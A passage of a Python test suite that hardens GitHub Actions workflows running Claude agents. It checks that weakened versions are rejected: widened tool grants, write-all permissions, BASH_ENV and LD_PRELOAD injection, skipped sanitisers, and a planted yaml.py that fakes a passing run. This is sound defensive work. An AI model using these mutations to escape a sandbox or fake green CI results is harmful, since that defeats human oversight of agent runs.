                             (base + " --add-dir=/tmp", "passes only"),
                             (base + " --settings '{\"permissions\":{}}'", "passes only"),
                             (base + " --mcp-config x.json", "passes only"),
                             (base + " --append-system-prompt hi", "passes only"),
                             (base + " --disallowedTools Write", "passes only"),
                             (base + " --model x#y --add-dir /", "carries no `#`"),
                             (base + " ${{ vars.EXTRA }}", "no expression but")):
            with self.subTest(args=args[-40:], expect=expect):
                self.assert_fails_with(self.with_args("agent", args), expect)

    def test_equals_spelling_of_accept_edits_remains_allowed(self):
        base = claude_step(BASE, "agent")["with"]["claude_args"]
        self.assertIn("--permission-mode acceptEdits", base)
        self.assert_allowed(self.with_args("agent", base.replace("--permission-mode acceptEdits",
                                                                 "--permission-mode=acceptEdits")))

    def test_settings_and_input_mutants_are_rejected(self):
        def fence_off(job):
            def mutate(wf):
                claude_step(wf, job)["with"]["settings"] = \
                    '{"permissions":{"blockReadsOutsideWorkingDirectories":false}}'
            mutate.__name__ = "fence off in " + job
            return mutate

        def no_settings(wf):
            del claude_step(wf, "agent")["with"]["settings"]

        def allow_write(wf):
            claude_step(wf, "agent")["with"]["settings"] = json.dumps(
                {"permissions": {"blockReadsOutsideWorkingDirectories": True, "allow": ["Write"]}})

        def extra_input(key):
            def mutate(wf):
                claude_step(wf, "agent")["with"][key] = "x"
            mutate.__name__ = key
            return mutate

        self.cases([(fence_off("agent"), "inline settings in `agent` are exactly"),
                    (fence_off("review-c1"), "inline settings in `review-c1` are exactly"),
                    (fence_off("referee-c2"), "inline settings in `referee-c2` are exactly"),
                    (fence_off("conflict-resolve"), "inline settings in `conflict-resolve` are exactly"),
                    (fence_off("agent-epic"), "inline settings in `agent-epic` are exactly"),
                    (no_settings, "takes exactly its inputs"),
                    (allow_write, "inline settings in `agent` are exactly")]
                   + [(extra_input(k), "takes exactly its inputs")
                      for k in ("plugins", "plugin_marketplaces", "path_to_claude_code_executable",
                                "show_full_output", "additional_permissions")])

    def test_anthropic_model_or_an_enabled_scrub_is_rejected_wherever_it_is_set(self):
        def model_env(wf):
            wf["jobs"]["agent"]["env"]["ANTHROPIC_MODEL"] = "claude-haiku-4-5"

        def step_env(wf):
            claude_step(wf, "agent").setdefault("env", {})["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] = "1"

        def workflow_env(wf):
            wf.setdefault("env", {})["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] = "true"

        def non_write_users(wf):
            claude_step(wf, "review-c2")["with"]["allowed_non_write_users"] = "0"

        def inline_settings(wf):
            st = claude_step(wf, "agent-epic")
            settings = json.loads(st["with"]["settings"])
            settings["env"]["CLAUDE_CODE_SUBPROCESS_ENV_SCRUB"] = "1"
            st["with"]["settings"] = json.dumps(settings)

        self.cases(((model_env, "sets no ANTHROPIC_MODEL"),
                    (step_env, "leaves CLAUDE_CODE_SUBPROCESS_ENV_SCRUB off"),
                    (workflow_env, "leaves CLAUDE_CODE_SUBPROCESS_ENV_SCRUB off"),
                    (non_write_users, "turns the scrub on"),
                    (inline_settings, "inline settings env in `agent-epic` leaves")))

    def test_checked_in_settings_enabling_the_scrub_is_rejected(self):
        settings = json.loads(SETTINGS.read_text())
        settings["env"] = {"CLAUDE_CODE_SUBPROCESS_ENV_SCRUB": "1"}
        self.assert_fails_with(copy.deepcopy(BASE),
                               ".claude/settings.json env leaves CLAUDE_CODE_SUBPROCESS_ENV_SCRUB off",
                               settings=settings)

    def test_explicit_scrub_opt_out_remains_allowed(self):
        self.assert_allowed(mutated(lambda wf: claude_step(wf, "agent").setdefault("env", {}).__setitem__(
            "CLAUDE_CODE_SUBPROCESS_ENV_SCRUB", "0")))


def grant_tests(wf, entry, flag="true"):
    """Add a test command to agent's and the epic's grant together — and to
    the referees' and the conflict resolution's, which copy agent's — and set
    the flag on both jobs and route's mirrors: by hand, what the renderer does
    from project.json's command_permissions.test."""
    for job in ("agent", "agent-epic") + SANDBOX_JOBS:
        st = claude_step(wf, job)
        st["with"]["claude_args"] = st["with"]["claude_args"].replace(
            '--allowedTools "Read,Glob,Grep', '--allowedTools "Read,Glob,Grep,' + entry, 1)
    for job, suffix in (("agent", "AGENT"), ("agent-epic", "EPIC")):
        wf["jobs"][job]["env"]["AGENT_CAN_RUN_TESTS"] = flag
        wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_" + suffix] = flag


class TestGrantAgreement(Checker):
    """Each implementer's AGENT_CAN_RUN_TESTS says what its grant says: route
    refuses a `## Reproduction` issue on the flag, before any spend."""

    def test_a_scoped_test_command_granted_and_flagged_passes_the_agreement_check(self):
        self.assert_only_unrendered(mutated(lambda wf: grant_tests(wf, "Bash(npm test:*)")))

    def test_flag_and_grant_disagreeing_is_rejected(self):
        def granted_unflagged(wf):
            grant_tests(wf, "Bash(npm test:*)", flag="false")

        def flagged_ungranted(wf):
            wf["jobs"]["agent"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_AGENT"] = "true"

        def epic_flagged_ungranted(wf):
            wf["jobs"]["agent-epic"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_EPIC"] = "true"

        def lane_tools_are_not_tests(wf):
            wf["jobs"]["agent-epic"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_EPIC"] = "true"

        def opencode_flagged_ungranted(wf):
            wf["jobs"]["agent-opencode"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_OPENCODE"] = "true"

        self.cases(((granted_unflagged, "on `agent` is 'true' exactly when"),
                    (granted_unflagged, "on `agent-epic` is 'true' exactly when"),
                    (flagged_ungranted, "on `agent` is 'true' exactly when"),
                    (epic_flagged_ungranted, "on `agent-epic` is 'true' exactly when"),
                    (lane_tools_are_not_tests, "on `agent-epic` is 'true' exactly when"),
                    (opencode_flagged_ungranted, "agent-opencode's AGENT_CAN_RUN_TESTS is 'true' exactly")))

    def test_a_test_grant_on_one_claude_implementer_only_is_rejected(self):
        def agent_only(wf):
            st = claude_step(wf, "agent")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                '"Read,Glob,Grep"', '"Read,Glob,Grep,Bash(npm test:*)"')
            wf["jobs"]["agent"]["env"]["AGENT_CAN_RUN_TESTS"] = "true"
            wf["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_AGENT"] = "true"
        self.assert_fails_with(mutated(agent_only), "exactly agent's grant plus the lot tools")

    def test_make_check_docs_reaches_a_referee_only_through_command_permissions(self):
        """The allow case beside the refusals: a project that wants its
        referees to run `make check-docs` grants it in command_permissions,
        knowingly, and it reaches agent and every referee alike — what the
        renderer would write, refused only for being written by hand."""
        self.assert_only_unrendered(mutated(lambda wf: grant_tests(wf, "Bash(make check-docs:*)")))

    def test_a_test_grant_the_referees_do_not_share_is_rejected(self):
        """A referee checks a finding against the tests the implementer could
        run, and reaches nothing more: its grant is agent's,
        entry for entry, whichever side moved."""
        def but_not_on(job):
            def mutate(wf):
                grant_tests(wf, "Bash(npm test:*)")
                st = claude_step(wf, job)
                st["with"]["claude_args"] = st["with"]["claude_args"].replace(",Bash(npm test:*)", "", 1)
            mutate.__name__ = "granted, but not on " + job
            return mutate

        def only_on(job):
            def mutate(wf):
                st = claude_step(wf, job)
                st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                    '--allowedTools "Read,Glob,Grep', '--allowedTools "Read,Glob,Grep,Bash(npm test:*)', 1)
            mutate.__name__ = "granted on " + job + " alone"
            return mutate

        self.cases([(but_not_on(job), "`%s`'s --allowedTools are exactly agent's grant" % job)
                    for job in SANDBOX_JOBS]
                   + [(only_on(job), "`%s`'s --allowedTools are exactly agent's grant" % job)
                      for job in ("referee-c2", "conflict-resolve")])


class EnvSanitiser(Checker):
    """A granted test command runs model-edited code, which can write GITHUB_ENV
    and GITHUB_PATH for every later step of the job."""

    def test_sanitiser_removed_moved_or_weakened_is_rejected(self):
        def removed(job):
            def mutate(wf):
                job_steps(wf, job).remove(step(wf, job, "sanitize"))
            mutate.__name__ = "removed from " + job
            return mutate

        def after_collect(job):
            def mutate(wf):
                st = job_steps(wf, job)
                s = step(wf, job, "sanitize")
                st.remove(s)
                st.insert(st.index(collect(wf, job)) + 1, s)
            mutate.__name__ = "after collect in " + job
            return mutate

        def edit(job, key, value):
            def mutate(wf):
                step(wf, job, "sanitize")[key] = value
            mutate.__name__ = "%s %s in %s" % (key, value, job)
            return mutate

        def less(wf):
            s = step(wf, "agent-epic", "sanitize")
            s["run"] = s["run"].replace('  echo "BASH_ENV="\n', "")

        cases = []
        for job in ("agent", "agent-opencode", "agent-epic"):
            cases += [(removed(job), "the env sanitiser exists once in `%s`" % job),
                      (after_collect(job), "immediately after the model step"),
                      (edit(job, "continue-on-error", True), "cannot be ignored"),
                      (edit(job, "if", "always()"), "cannot be ignored"),
                      (edit(job, "run", "bash .github/sanitize"), "runs exactly its pinned inline text")]
        cases += [(less, "runs exactly its pinned inline text"),
                  (edit("agent", "shell", "/tmp/x {0}"), "uses a shell this suite can read")]
        self.cases(cases)

    def test_sanitiser_clears_the_loader_variables_and_prepends_system_bins(self):
        sanitize = step(BASE, "agent", "sanitize")
        with tempfile.TemporaryDirectory() as tmp:
            env_file, path_file = Path(tmp) / "env", Path(tmp) / "path"
            proc = subprocess.run(["/bin/bash", "--noprofile", "--norc", "-e", "-o", "pipefail",
                                   "-c", sanitize["run"]],
                                  env={"GITHUB_ENV": str(env_file), "GITHUB_PATH": str(path_file)},
                                  capture_output=True, text=True, timeout=HANG_TIMEOUT)
            self.assertEqual(proc.returncode, 0, proc.stderr)
            self.assertEqual(path_file.read_text().split(), ["/usr/bin", "/bin"])
            for var in ("BASH_ENV", "LD_PRELOAD", "DYLD_INSERT_LIBRARIES"):
                self.assertIn(var + "=\n", env_file.read_text())
            # The runner refuses NODE_OPTIONS from $GITHUB_ENV; it is cleared
            # in the step's own env instead.
            self.assertNotIn("NODE_OPTIONS", env_file.read_text())
            self.assertEqual(sanitize["env"]["NODE_OPTIONS"], "")


SECRET = "sk-ant-oat01-FIXTURE-SECRET-must-not-leak"


class Diagnostics(Checker):
    """agent-diagnose, from the copy set aside before the model, after every
    model run; never the raw execution file."""

    def test_diagnostics_wiring_mutants_are_rejected(self):
        def from_checkout(job):
            def mutate(wf):
                step(wf, job, "diagnose")["run"] = step(wf, job, "diagnose")["run"].replace(
                    '"$RUNNER_TEMP/agent-diagnose"', ".github/agent-diagnose", 1)
            mutate.__name__ = "from checkout in " + job
            return mutate

        def copy_after_model(wf):
            st = job_steps(wf, "agent")
            aside = step(wf, "agent", "aside")
            st.remove(aside)
            st.insert(st.index(claude_step(wf, "agent")) + 1, aside)

        def second_write(wf):
            step(wf, "review-c1", "diagnose")["run"] = \
                'cp .agent-review/x "$RUNNER_TEMP/agent-diagnose"\n' + step(wf, "review-c1", "diagnose")["run"]

        def always(wf):
            step(wf, "agent-epic", "diagnose")["if"] = "always()"

        def bash_env(wf):
            step(wf, "referee-c3", "diagnose")["env"]["BASH_ENV"] = "/tmp/x"

        def no_slot(wf):
            del step(wf, "agent", "diagnose")["env"]["AGENT_TOKEN_SLOT"]

        def slot_suffix(wf):
            step(wf, "agent", "diagnose")["env"]["AGENT_TOKEN_SLOT"] = "${{ needs.route.outputs.slot }}"

        def raw_upload(wf):
            next(s for s in job_steps(wf, "agent") if (s.get("with") or {}).get("name") == "agent-diagnostics")[
                "with"]["path"] = "${{ runner.temp }}/claude-execution-output.json"

        def events_upload(wf):
            next(s for s in job_steps(wf, "agent-opencode")
                 if (s.get("with") or {}).get("name") == "agent-diagnostics")[
                "with"]["path"] = "${{ runner.temp }}/opencode-events.ndjson"

        def long_retention(wf):
            next(s for s in job_steps(wf, "review-c2")
                 if (s.get("with") or {}).get("name") == "diagnostics-review-c2")["with"]["retention-days"] = 90

        def no_diagnose(wf):
            job_steps(wf, "agent-opencode").remove(step(wf, "agent-opencode", "diagnose"))

        self.cases(((from_checkout("agent"), "never runs the diagnostics script from the model-writable"),
                    (from_checkout("review-conflict"), "never runs the diagnostics script from the model-writable"),
                    (from_checkout("conflict-resolve"), "never runs the diagnostics script from the model-writable"),
                    (copy_after_model, "before the model runs"),
                    (second_write, "writes the diagnostics copy once"),
                    (always, "run whatever the model step did, once the copy exists"),
                    (bash_env, "from route and no other env"),
                    (no_slot, "from route and no other env"),
                    (slot_suffix, "from route and no other env"),
                    (raw_upload, "uploads a raw execution record"),
                    (events_upload, "uploads a raw execution record"),
                    (long_retention, "for 7 days"),
                    (no_diagnose, "diagnoses its model run once")))

    def test_the_diagnose_step_runs_the_set_aside_script_on_the_run_record(self):
        """The real step text, on a fixture record: the copy runs, the output
        lands where the upload looks, and the fixture's secret stays out."""
        with tempfile.TemporaryDirectory() as tmp:
            rt = Path(tmp) / "rt"
            rt.mkdir()
            shutil.copy(ROOT / ".github/agent-diagnose", rt / "agent-diagnose")
            (rt / "claude-execution-output.json").write_text(json.dumps([
                {"type": "system", "subtype": "init", "model": "claude-opus-5-5"},
                {"type": "assistant", "message": {"content": [{"type": "text", "text": SECRET}]}},
                {"type": "result", "subtype": "success", "is_error": False, "num_turns": 3,
                 "permission_denials": [{"tool_name": "Write", "tool_input": {"content": SECRET}}]}]))
            summary = Path(tmp) / "summary"
            env = {"PATH": tool_path("jq"), "RUNNER_TEMP": str(rt), "GITHUB_STEP_SUMMARY": str(summary),
                   "AGENT_TOKEN_SLOT": "2"}
            result = run_bash(step(BASE, "agent", "diagnose")["run"], tmp, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            out = (rt / "agent-diagnostics/diagnostics.json").read_text()
            self.assertTrue(json.loads(out)["available"], out)
            self.assertNotIn(SECRET, out + (summary.read_text() if summary.exists() else ""))


class SuiteRunsOutsideTheCheckout(unittest.TestCase):
    """The suite's interpreter must not import a module from the tree it
    judges: a root yaml.py that exits 0 would otherwise report a broken
    workflow green before a single assertion ran."""

    def run_suite_in_copy(self, mutate):
        with tempfile.TemporaryDirectory() as tmp:
            tree = Path(tmp) / "repo"
            # .skeleton/ for the renderer, the templates and project.json the
            # suite renders the workflows from.
            for part in (".github", ".claude", ".skeleton"):
                shutil.copytree(ROOT / part, tree / part, ignore=shutil.ignore_patterns("__pycache__"))
            # The harness target the suite reads to see every lane suite run.
            shutil.copy2(ROOT / "skeleton.mk", tree / "skeleton.mk")
            (tree / "yaml.py").write_text("import os\nos._exit(0)\n")
            mutate(tree)
            return subprocess.run(["bash", str(tree / ".github/workflows/agent-workflows.test.sh")],
                                  cwd=tree, capture_output=True, text=True, timeout=HANG_TIMEOUT)

    def test_a_planted_yaml_module_cannot_turn_a_broken_workflow_green(self):
        def break_permissions(tree):
            wf = tree / ".github/workflows/agent-implement.yml"
            text = wf.read_text()
            self.assertIn("permissions: {}", text)
            wf.write_text(text.replace("permissions: {}", "permissions: write-all", 1))
        result = self.run_suite_in_copy(break_permissions)
        self.assertNotEqual(result.returncode, 0, result.stdout[-400:])
        self.assertIn("permissions: {}", result.stdout)

    def test_a_missing_renderer_fails_rather_than_crashes(self):
        result = self.run_suite_in_copy(lambda tree: (tree / ".skeleton/render").unlink())
        self.assertNotEqual(result.returncode, 0, result.stdout[-400:])
        self.assertIn("FAIL the checked-in workflows are exactly what .skeleton/render makes", result.stdout)
        self.assertNotIn("Traceback", result.stderr)

    def test_the_copied_tree_still_passes_unbroken(self):
        result = self.run_suite_in_copy(lambda tree: None)
        self.assertEqual(result.returncode, 0, result.stdout[-400:])

    def test_a_gate_pip_step_run_from_the_checkout_is_rejected(self):
        def pip_in_checkout(tree):
            gate = tree / ".github/workflows/gate.yml"
            text = gate.read_text()
            self.assertIn("working-directory: ${{ runner.temp }}", text)
            gate.write_text(text.replace("        working-directory: ${{ runner.temp }}\n", "", 1))
        result = self.run_suite_in_copy(pip_in_checkout)
        self.assertNotEqual(result.returncode, 0, result.stdout[-400:])
        self.assertIn("from runner.temp, not the checkout", result.stdout)


def review_model(workflow, job="review-c1"):
    return step(workflow, job, "model")


def review_input_step(workflow, job="review-c1"):
    """The step handing the reviewer what it reviews, before the model."""
    marker = {"review-c1": 'cp "$RUNNER_TEMP/agent/agent.patch" .agent-review/',
              "review-c2": 'cp "$RUNNER_TEMP/delta/delta.patch" .agent-review/delta.patch',
              "review-c3": 'cp "$RUNNER_TEMP/delta/delta.patch" .agent-review/delta.patch',
              "review-conflict": 'cp "$RUNNER_TEMP/before/agent.patch" .agent-review/candidate.patch'}[job]
    return next(s for s in job_steps(workflow, job) if marker in str(s.get("run", "")))


def issue_step(workflow, job="review-c1"):
    return next(s for s in job_steps(workflow, job)
                if "printf '%s' \"$ISSUE_BODY\" > .agent-review/issue-body.md" in str(s.get("run", "")))


def set_review_args(extra=None, replace=None, job="review-c1"):
    def mutate(wf):
        w = review_model(wf, job)["with"]
        args = " ".join(w["claude_args"].split())
        if replace:
            args = args.replace(*replace)
        w["claude_args"] = args + (" " + extra if extra else "")
    mutate.__name__ = "%s %s" % (job, extra or replace)
    return mutate


class ReviewJob(Checker):
    """Every review of the loop: its own job, read-only, the review grant,
    fed what it reviews and the event body, its envelope stamped by the
    default branch's script set aside before the model."""

    def each(self, cases, jobs=REVIEW_JOBS):
        """Each (mutate(wf, job), expect % {"job": job}) on each job."""
        for job in jobs:
            for mutate, expect in cases:
                with self.subTest(job=job, mutation=mutate.__name__):
                    wf = copy.deepcopy(BASE)
                    mutate(wf, job)
                    self.assertNotEqual(wf, BASE, "the mutant changed nothing")
                    self.assert_fails_with(wf, expect % {"job": job})

    def test_review_job_shape_mutants_are_rejected(self):
        def write_perm(wf, job):
            wf["jobs"][job]["permissions"]["pull-requests"] = "write"

        def second_model(wf, job):
            job_steps(wf, job).append(copy.deepcopy(review_model(wf, job)))

        def checkout_ref(wf, job):
            job_steps(wf, job)[0]["with"]["ref"] = "${{ github.head_ref }}"

        def checkout_persists(wf, job):
            del job_steps(wf, job)[0]["with"]["persist-credentials"]

        def download_in_tree(wf, job):
            next(s for s in job_steps(wf, job) if str(s.get("uses", "")).startswith("actions/download-artifact@")
                 and s["with"]["name"] != "agent-epic")["with"]["path"] = ".agent"

        def download_after_model(wf, job):
            js = job_steps(wf, job)
            dl = next(s for s in js if str(s.get("uses", "")).startswith("actions/download-artifact@")
                      and s["with"]["name"] != "agent-epic")
            js.remove(dl)
            js.insert(js.index(review_model(wf, job)) + 1, dl)

        def other_checkout_sha(wf, job):
            job_steps(wf, job)[0]["uses"] = "actions/checkout@" + "0" * 40

        # The model step itself carries continue-on-error now (the referees'
        # salvage, decided by `finished`): what may not is any step after it.
        def ignorable_model(wf, job):
            step(wf, job, "stamp")["continue-on-error"] = True

        def conditional_model(wf, job):
            review_model(wf, job)["if"] = "needs.route.outputs.epic != 'true'"

        def no_written_check(wf, job):
            st = step(wf, job, "stamp")
            st["run"] = st["run"].replace("test -s .agent-review/review.md\n", "", 1)

        def upload_the_checkout(wf, job):
            next(s for s, w in [(s, s.get("with") or {}) for s in job_steps(wf, job)]
                 if str(w.get("name", "")).startswith("review-opus"))["with"]["path"] = ".agent-review/"

        def upload_kept_a_week(wf, job):
            next(s for s, w in [(s, s.get("with") or {}) for s in job_steps(wf, job)]
                 if str(w.get("name", "")).startswith("review-opus"))["with"]["retention-days"] = 7

        def extra_env(wf, job):
            wf["jobs"][job]["env"]["BASH_ENV"] = "/tmp/x"

        def model_id_moved(wf, job):
            review_model(wf, job)["id"] = "review_model"

        self.each(((write_perm, "job `%(job)s` holds exactly contents: read"),
                   (second_model, "job `%(job)s` invokes the model exactly once"),
                   (checkout_ref, "the checkout in `%(job)s` is the trusted default branch, not a ref"),
                   (checkout_persists, "the checkout in `%(job)s` persists no credential"),
                   (download_in_tree, "`%(job)s` downloads each input to exactly a directory of its own"),
                   (download_after_model, "`%(job)s` downloads each input to exactly a directory of its own"),
                   (other_checkout_sha, "in `%(job)s` is pinned to the SHA agent uses"),
                   (ignorable_model, "no step in `%(job)s` is ignorable but the model and its diagnostics"),
                   (conditional_model, "no step in `%(job)s` is conditional but the epic briefs"),
                   (no_written_check, "job `%(job)s` fails when the model wrote no prose review"),
                   (upload_the_checkout, "job `%(job)s` validates the stamped envelope"),
                   (upload_kept_a_week, "job `%(job)s` validates the stamped envelope"),
                   (extra_env, "the env of `%(job)s` is the review model alone"),
                   (model_id_moved, "job `%(job)s` invokes the model exactly once, in its step `model`")))
        # The first jobs after the implementers run only after one succeeded.
        for job in ("review-c1", "openrouter-c1"):
            with self.subTest(job=job, mutation="always"):
                self.assert_fails_with(mutated(lambda wf: wf["jobs"][job].__setitem__(
                    "if", "${{ always() && needs.route.outputs.ready == 'true' }}")),
                    "job `%s` runs on exactly its condition" % job)

    def test_review_input_step_mutants_are_rejected(self):
        def append(line):
            def mutate(wf, job):
                review_input_step(wf, job)["run"] += line + "\n"
            mutate.__name__ = line[:40]
            return mutate

        def body_from_other_env(wf, job):
            issue_step(wf, job)["env"]["ISSUE_BODY"] = "${{ steps.x.outputs.body }}"

        def body_from_artifact(wf, job):
            st = issue_step(wf, job)
            st["run"] = st["run"].replace("printf '%s' \"$ISSUE_BODY\" > .agent-review/issue-body.md",
                                          'cp "$RUNNER_TEMP/agent/issue-body.md" .agent-review/issue-body.md')

        def briefs_from_artefact(wf, job):
            st = next(s for s in job_steps(wf, job) if "briefs" in str(s.get("run", "")))
            st["run"] = st["run"].replace("$RUNNER_TEMP/epic/briefs", "$RUNNER_TEMP/agent/briefs")

        def briefs_always(wf, job):
            del next(s for s in job_steps(wf, job) if (s.get("with") or {}).get("name") == "agent-epic")["if"]

        def no_briefs(wf, job):
            js = job_steps(wf, job)
            js.remove(next(s for s in js if 'cp -R "$RUNNER_TEMP/epic/briefs" .agent-review/lots'
                           in str(s.get("run", ""))))

        copies = "job `%(job)s` copies only the default branch's scripts aside"
        self.each(((append('cp -r "$RUNNER_TEMP/agent" .agent-review/'), copies),
                   (append('cp .agent/pr-body.md .agent-review/body.md'), copies),
                   (append('cp "$RUNNER_TEMP/../x" .agent-review/x'), copies),
                   (body_from_artifact, "writes issue-body.md from the event, never from the artefact"),
                   (append("bash .github/agent-pick-token"), "job `%(job)s` runs bash only as the diagnostics"),
                   (append("git apply .agent-review/agent.patch"), "runs no project code and never applies"),
                   (append("cd src && npm test"), "runs no project code and never applies"),
                   (append("make all"), "runs no project code and never applies"),
                   (append('printf x > "$RUNNER_TEMP/agent/agent.patch"'), "writes issue-body.md from the event"),
                   (body_from_other_env, "writes issue-body.md from the event"),
                   (briefs_from_artefact, "copies only the default branch's scripts aside"),
                   (briefs_always, "`%(job)s` downloads each input to exactly a directory of its own"),
                   (no_briefs, "job `%(job)s` hands the reviewer route's lot briefs in epic mode")))

    def test_a_later_review_not_handed_the_delta_and_the_candidate_is_rejected(self):
        def without(name):
            def mutate(wf, job):
                js = job_steps(wf, job)
                for s in [s for s in js if (s.get("with") or {}).get("name") == name % {"n": int(job[-1]) - 1}]:
                    js.remove(s)
            mutate.__name__ = "without " + name
            return mutate

        self.each(((without("delta-c%(n)d"), "job `%(job)s` is handed"),
                   (without("candidate-c%(n)d"), "job `%(job)s` is handed")), ("review-c2", "review-c3"))
        self.each(((lambda wf, job: job_steps(wf, job).remove(next(
            s for s in job_steps(wf, job) if (s.get("with") or {}).get("name") == "candidate-conflict")),
            "job `%(job)s` is handed"),), ("review-conflict",))

    def test_review_running_a_script_the_reviewer_could_write_is_rejected(self):
        """The stamp of an envelope runs the default branch's copy, set aside
        before the model: a script from the checkout, or from the reviewer's
        own directory, after the model is a program the reviewer wrote."""
        def from_checkout(wf, job):
            job_steps(wf, job).append({"name": "mutant", "run": "python3 -I .github/agent-review-validate x y\n"})

        def from_its_dir(wf, job):
            job_steps(wf, job).append({"name": "mutant", "run": "python3 -I .agent-review/stamp.py\n"})

        def before_the_model(wf, job):
            js = job_steps(wf, job)
            js.insert(js.index(review_model(wf, job)),
                      {"name": "mutant", "run": 'python3 -I "$RUNNER_TEMP/agent-review-stamp" envelope\n'})

        def set_aside_after(wf, job):
            js = job_steps(wf, job)
            aside = step(wf, job, "aside")
            js.remove(aside)
            js.insert(js.index(review_model(wf, job)) + 1, aside)

        python = "job `%(job)s` runs python3 only after the model, on a copy of the default branch's script"
        self.each(((from_checkout, "job `%(job)s` runs nothing from the checkout's .github/ once the model has run"),
                   (from_its_dir, python), (before_the_model, python),
                   (set_aside_after, "job `%(job)s` sets the default branch's diagnostics, stamp, validator")))

    def test_an_envelope_stamped_with_the_models_word_is_rejected(self):
        """Who reviewed, the cycle, the commit and the patch are the job's: each
        flag of the stamp moved off the job's own
        value, or the stamp run where it can be skipped, is refused."""
        def flag(old, new):
            def mutate(wf, job):
                st = step(wf, job, "stamp")
                self.assertIn(old, st["run"])
                st["run"] = st["run"].replace(old, new, 1)
            mutate.__name__ = "%s -> %s" % (old, new)
            return mutate

        def base_from_the_model(wf, job):
            step(wf, job, "stamp")["env"]["BASE_SHA"] = "${{ steps.model.outputs.base }}"

        def stamp_ignorable(wf, job):
            step(wf, job, "stamp")["continue-on-error"] = True

        def unvalidated(wf, job):
            st = step(wf, job, "stamp")
            st["run"] = "".join(ln for ln in st["run"].splitlines(True) if "agent-review-validate" not in ln)

        stamped = "job `%(job)s` stamps its envelope after the model"
        self.each(((flag("--reviewer opus-", "--reviewer openrouter-"), stamped),
                   (flag('--model "$AGENT_REVIEW_MODEL"', "--model claude-opus-5-5"), stamped),
                   (flag("--findings-file .agent-review/envelope.json", "--findings-file .agent-review/x.json"),
                    stamped),
                   (flag('--usage "$RUNNER_TEMP/diagnostics/usage.json"', '--usage .agent-review/usage.json'),
                    stamped),
                   (base_from_the_model, stamped), (stamp_ignorable, stamped),
                   (unvalidated, "job `%(job)s` validates the stamped envelope against the default branch's")))
        self.each(((flag("--cycle 1 --scope full", "--cycle 2 --scope full"), stamped),
                   (flag("--patch \"$RUNNER_TEMP/agent/agent.patch\"", '--patch "$RUNNER_TEMP/x.patch"'), stamped)),
                  ("review-c1",))
        self.each(((flag("--scope delta", "--scope full"), stamped),), ("review-c2", "review-c3"))
        self.each(((flag("--scope conflict", "--scope delta"), stamped),), ("review-conflict",))

    def test_review_grant_mutants_are_rejected(self):
        for job in REVIEW_JOBS:
            self.cases(((set_review_args("--tools Bash", job=job), "passes only"),
                        (set_review_args("--settings x.json", job=job), "passes only"),
                        (set_review_args("--mcp-config x.json", job=job), "passes only"),
                        (set_review_args("--add-dir /", job=job), "passes only"),
                        (set_review_args("--setting-sources user", job=job), "passes only"),
                        (set_review_args("--fallback-model x", job=job), "passes no `--fallback-model`"),
                        (set_review_args(replace=("--restricted ", ""), job=job),
                         "the review in `%s` passes --restricted once, as a bare switch" % job),
                        (set_review_args(replace=("--restricted ", "--restricted=false "), job=job),
                         "the review in `%s` passes --restricted once, as a bare switch" % job),
                        (set_review_args(replace=("--strict-mcp-config ", ""), job=job),
                         "passes --strict-mcp-config once, as a bare switch"),
                        (set_review_args(replace=("acceptEdits", "default"), job=job),
                         "permission mode is acceptEdits in `%s`" % job),
                        (set_review_args('--allowedTools "Bash(npm test:*)"', job=job),
                         "the review in `%s` is granted exactly Read, Glob, Grep and its one reader" % job),
                        (set_review_args(replace=("Read,Glob,Grep", "Read,Glob,Grep,Edit"), job=job),
                         "the review in `%s` is granted exactly Read, Glob, Grep and its one reader" % job),
                        (set_review_args(replace=('--disallowedTools "Bash,', '--disallowedTools "'), job=job),
                         "the review in `%s` denies Bash outright" % job),
                        (set_review_args(replace=("--max-turns 300", "--max-turns 30"), job=job),
                         "`--max-turns` in `%s`" % job),
                        (set_review_args(replace=("--max-turns 300", "--max-turns 1500"), job=job),
                         "`--max-turns` in `%s`" % job),
                        (set_review_args(replace=("--model ${{ env.AGENT_REVIEW_MODEL }}", "--model claude-haiku-4-5"),
                                         job=job), "the Claude step in `%s` runs its role's model" % job)))

    def test_review_input_mutants_are_rejected(self):
        def extra_input(wf, job):
            review_model(wf, job)["with"]["plugins"] = "x@y"

        def settings(wf, job):
            review_model(wf, job)["with"]["settings"] = "{}"

        def title_in_prompt(wf, job):
            review_model(wf, job)["with"]["prompt"] += " ${{ github.event.issue.title }}"

        def no_issue_in_prompt(wf, job):
            review_model(wf, job)["with"]["prompt"] = review_model(wf, job)["with"]["prompt"].replace(
                ".agent-review/issue-body.md", "the issue")

        def no_envelope_in_prompt(wf, job):
            review_model(wf, job)["with"]["prompt"] = review_model(wf, job)["with"]["prompt"].replace(
                ".agent-review/envelope.json", ".agent-review/findings.json")

        self.each(((extra_input, "the model step in `%(job)s` takes exactly its inputs"),
                   (settings, "inline settings in `%(job)s` are exactly"),
                   (title_in_prompt, "the prompt in `%(job)s` interpolates nothing"),
                   (no_issue_in_prompt, "the prompt in `%(job)s` names what it is handed"),
                   (no_envelope_in_prompt, "the prompt in `%(job)s` names what it is handed")))

    def test_a_wider_deny_list_on_the_reviewer_remains_allowed(self):
        for job in REVIEW_JOBS:
            with self.subTest(job=job):
                self.assert_allowed(mutated(set_review_args(
                    replace=('--disallowedTools "Bash"', '--disallowedTools "Bash,WebFetch"'), job=job)))

    def test_the_issue_and_the_patch_reach_the_reviewer_from_the_event_and_the_artefact_alone(self):
        """The checked-in steps, run: the event's body, never the artefact's
        copy the implementer could rewrite, and the patch as text."""
        with tempfile.TemporaryDirectory() as tmp:
            tmp = Path(tmp)
            artefact = tmp / "runner/agent"
            artefact.mkdir(parents=True)
            (artefact / "agent.patch").write_text("diff --git a/x b/x\n")
            (artefact / "issue-body.md").write_text("REWRITTEN BY THE IMPLEMENTER\n")
